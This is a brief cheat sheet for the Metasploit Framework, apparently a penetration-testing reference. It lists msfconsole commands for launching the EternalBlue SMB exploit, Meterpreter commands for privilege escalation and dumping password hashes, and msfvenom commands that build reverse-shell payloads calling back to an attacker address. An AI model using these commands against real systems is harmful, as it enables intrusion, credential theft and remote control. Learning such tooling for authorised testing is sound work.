# Metasploit Framework

- **Official Link**: https://www.metasploit.com/ | https://github.com/rapid7/metasploit-framework
- **Category**: Exploitation & Post-Exploitation Framework
- **Install**: Pre-installed on Kali Linux; or via Rapid7 installer.

## Core Commands (`msfconsole`)
```bash
msfconsole -q                          # Start quietly
search eternalblue                     # Search modules
use exploit/windows/smb/ms17_010_eternalblue
show options                           # View required parameters
set RHOSTS 10.10.10.10                 # Set target IP
set LHOST 10.10.14.5                   # Set attacker IP
check                                  # Check if target is vulnerable
exploit / run                          # Launch exploit
```

## Meterpreter Essentials
```text
sysinfo                                # Target OS & architecture
getuid                                 # Current user
getsystem                              # Attempt privilege escalation
hashdump                               # Dump SAM hashes (Windows)
shell                                  # Drop into OS shell
background                             # Background current session
```

## `msfvenom` (Payload Generator)
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf > shell.elf
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe > shell.exe
```
